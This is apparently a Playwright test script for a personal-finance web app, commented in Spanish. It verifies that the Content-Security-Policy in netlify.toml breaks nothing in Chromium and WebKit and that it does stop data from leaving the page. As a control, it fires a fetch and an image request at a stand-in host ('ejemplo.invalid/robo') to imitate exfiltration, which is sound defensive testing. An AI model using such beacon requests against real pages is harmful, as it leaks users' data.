// spec 6v8.11 f (S1 de la revisión de seguridad, 14 nov): la política de seguridad del contenido (CSP) de netlify.toml no rompe nada
// y sí corta la salida de datos. Un servidor local sirve app/ con los encabezados que lee de netlify.toml.
// En Chromium y en WebKit (el motor de Safari) recorre la bienvenida, el ejemplo, las 4 pestañas, Ajustes, todas las hojas sh*() sin
// argumentos, Armá tu plan, el CSV, el respaldo, el service worker, la encuesta y la guía, y cuenta los eventos securitypolicyviolation: 0.
// Control: un fetch y una imagen a otro dominio TIENEN que dar violación; sin el encabezado (la segunda vuelta) no dan ninguna.
// Uso (desde pruebas/): NODE_PATH=$(npm root -g) node v8/csp.cjs   · MOTORES=chromium · WEBKIT=ruta a pw_run.sh (si no está en PLAYWRIGHT_BROWSERS_PATH)
// SIN_CSP=1 sirve sin el encabezado: la parte que pide que se corte la salida tiene que fallar.
const { chromium, webkit } = require('playwright');
const http = require('http'), path = require('path'), fs = require('fs');
const RAIZ = path.join(__dirname, '..', '..');
const APP = path.join(RAIZ, 'app');
const CHROME = process.env.CHROME || '/opt/pw-browsers/chromium-1243/chrome-linux64/chrome';
const WEBKIT = process.env.WEBKIT || (fs.existsSync('/tmp/claude-0/pwb/webkit-2359/pw_run.sh') ? '/tmp/claude-0/pwb/webkit-2359/pw_run.sh' : undefined);
const MOTORES = (process.env.MOTORES || 'chromium,webkit').split(',');
const fallas = []; let casos = 0;
const ok = (c, m) => { casos++; if (!c) fallas.push(m); };

// los encabezados de [[headers]] for = "/*" en netlify.toml
function encabezados() {
  const t = fs.readFileSync(path.join(RAIZ, 'netlify.toml'), 'utf8'), h = {};
  const m0 = t.match(/^[ \t]*\[headers\.values\][ \t]*$/m); if (!m0) return h;   // la línea de la tabla, no la que la nombra en un comentario
  for (const l of t.slice(m0.index).split('\n').slice(1)) { if (/^\s*\[/.test(l)) break; const m = l.match(/^\s*([A-Za-z-]+)\s*=\s*"(.*)"\s*$/); if (m) h[m[1]] = m[2]; }
  return h;
}
const TIPOS = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.css': 'text/css', '.png': 'image/png', '.webp': 'image/webp', '.svg': 'image/svg+xml',
  '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.ico': 'image/x-icon', '.jpg': 'image/jpeg' };
function servir(cab) {
  return new Promise(r => { const s = http.createServer((q, w) => {
    let p = decodeURIComponent(new URL(q.url, 'http://x').pathname); if (p.endsWith('/')) p += 'index.html';
    const f = path.join(APP, path.normalize(p)); if (!f.startsWith(APP) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { w.writeHead(404, cab); return w.end('no'); }
    w.writeHead(200, { ...cab, 'content-type': TIPOS[path.extname(f)] || 'application/octet-stream' }); fs.createReadStream(f).pipe(w);
  }); s.listen(0, '127.0.0.1', () => r(s)); });
}
const ESPIA = () => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push({ dir: e.violatedDirective || e.effectiveDirective, uri: String(e.blockedURI).slice(0, 80) })); };

async function vuelta(motor, conCSP) {
  const cab = encabezados(); if (!conCSP) delete cab['Content-Security-Policy'];
  const s = await servir(cab), base = `http://127.0.0.1:${s.address().port}/`;
  const br = motor === 'webkit' ? await webkit.launch(WEBKIT ? { executablePath: WEBKIT } : {}) : await chromium.launch({ executablePath: CHROME });
  const ctx = await br.newContext({ viewport: { width: 390, height: 844 }, acceptDownloads: true });
  await ctx.addInitScript(ESPIA);
  const pg = await ctx.newPage(); const err = []; pg.on('pageerror', e => err.push(String(e.message).slice(0, 140)));
  const res = { motor, conCSP };
  const r0 = await pg.goto(base + 'index.html');
  res.cabecera = r0.headers()['content-security-policy'] || '';
  await pg.waitForFunction(() => typeof loadDemo === 'function'); await pg.waitForTimeout(800);
  // el recorrido: bienvenida, ejemplo, pestañas, hojas, Armá tu plan, CSV y respaldo
  res.recorrido = await pg.evaluate(async () => {
    const espera = ms => new Promise(r => setTimeout(r, ms)); const hecho = { hojas: 0, fallaron: [] };
    loadDemo('base'); S.toured = true; save(true);
    for (const tb of ['today', 'debts', 'savings', 'progress']) { tab = tb; render(); await espera(250); }
    const sh = Object.keys(window).filter(k => /^sh[A-Z]/.test(k) && typeof window[k] === 'function' && window[k].length === 0);
    for (const k of sh) { try { closeSheet(true); window[k](); hecho.hojas++; } catch (e) { hecho.fallaron.push(k); } await espera(120); }
    try { closeSheet(true); } catch (e) {}
    try { tab = 'today'; render(); if (typeof wizOpen === 'function') { wizOpen(); await espera(400); } } catch (e) { hecho.fallaron.push('wizOpen'); }
    return hecho;
  });
  await pg.reload(); await pg.waitForFunction(() => typeof csv === 'function');
  for (const a of ['csv', 'backup']) {
    try { const [dl] = await Promise.all([pg.waitForEvent('download', { timeout: 5000 }), pg.evaluate(x => { const b = document.createElement('button'); b.dataset.action = x; b.hidden = false; document.body.appendChild(b); b.click(); b.remove(); }, a)]); res[a] = !!(await dl.path()); }
    catch (e) { res[a] = false; }
  }
  // service worker
  res.sw = await pg.evaluate(async () => { if (!('serviceWorker' in navigator)) return 'sin'; try { await navigator.serviceWorker.register('sw.js'); const r = await Promise.race([navigator.serviceWorker.ready, new Promise(x => setTimeout(() => x(null), 8000))]); return r && r.active ? 'activo' : 'no'; } catch (e) { return 'error: ' + e.message; } });
  res.app = await pg.evaluate(() => window.__csp.slice());
  for (const p of ['encuesta.html', 'guia.html']) { await pg.goto(base + p); await pg.waitForTimeout(800); res[p] = await pg.evaluate(() => window.__csp.slice()); }
  // control: sacar datos a otro dominio
  await pg.goto(base + 'index.html'); await pg.waitForTimeout(500);
  res.salida = await pg.evaluate(async () => { window.__csp = []; try { await fetch('https://ejemplo.invalid/robo?d=1', { mode: 'no-cors' }); } catch (e) {}
    const im = new Image(); im.src = 'https://ejemplo.invalid/robo.png'; await new Promise(r => setTimeout(r, 600)); return window.__csp.slice(); });
  res.err = err;
  await ctx.close(); await br.close(); s.close();
  return res;
}

(async () => {
  const cab = encabezados(), csp = cab['Content-Security-Policy'] || '';
  ok(/connect-src 'self'/.test(csp) && /img-src 'self' data: blob:/.test(csp) && /object-src 'none'/.test(csp) && /frame-ancestors 'none'/.test(csp) && /base-uri 'none'/.test(csp), `netlify.toml sin la CSP de 6v8.11 f («${csp.slice(0, 80)}»)`);
  ok(cab['Referrer-Policy'] === 'no-referrer', 'netlify.toml sin Referrer-Policy: no-referrer');
  const sinCSP = process.env.SIN_CSP === '1';
  for (const m of MOTORES) {
    let a, b;
    try { a = await vuelta(m, !sinCSP); } catch (e) { ok(false, `${m}: se cayó la vuelta con CSP: ${String(e.message).slice(0, 160)}`); continue; }
    ok(sinCSP || a.cabecera === csp, `${m}: el servidor no mandó la CSP`);
    ok(a.recorrido.hojas >= 20, `${m}: solo se abrieron ${a.recorrido.hojas} hojas`);
    ok(!a.app.length, `${m}: ${a.app.length} violaciones en la app: ${JSON.stringify(a.app.slice(0, 3))}`);
    ok(!a['encuesta.html'].length && !a['guia.html'].length, `${m}: violaciones en encuesta o guía: ${JSON.stringify(a['encuesta.html'].concat(a['guia.html']).slice(0, 3))}`);
    ok(a.csv && a.backup, `${m}: el CSV (${a.csv}) o el respaldo (${a.backup}) no se bajó`);
    ok(a.sw === 'activo', `${m}: el service worker quedó «${a.sw}»`);
    ok(a.salida.length >= 2 && a.salida.every(v => /connect-src|img-src/.test(v.dir)), `${m}: un fetch y una imagen a otro dominio no se cortaron (${JSON.stringify(a.salida)})`);
    ok(!a.err.length, `${m}: errores de consola: ${a.err.slice(0, 3).join(' | ')}`);
    if (!sinCSP) {   // la segunda vuelta, sin el encabezado: el control no corta nada (así se ve que la prueba de arriba mide la CSP)
      try { b = await vuelta(m, false); ok(b.salida.length === 0, `${m}: sin CSP igual hubo violaciones (${JSON.stringify(b.salida)})`); } catch (e) { ok(false, `${m}: se cayó la vuelta sin CSP: ${String(e.message).slice(0, 160)}`); }
    }
    console.log(JSON.stringify({ motor: m, hojas: a.recorrido.hojas, no_abrieron: a.recorrido.fallaron, violaciones_app: a.app.length, sw: a.sw, salida_cortada: a.salida.length, sin_csp_cortada: b ? b.salida.length : null }));
  }
  console.log(`${casos - fallas.length} de ${casos} · CSP de netlify.toml en ${MOTORES.join(' y ')} (spec 6v8.11 f)`);
  for (const f of fallas.slice(0, 20)) console.log(' ✗ ' + f);
  process.exit(fallas.length ? 1 : 0);
})();
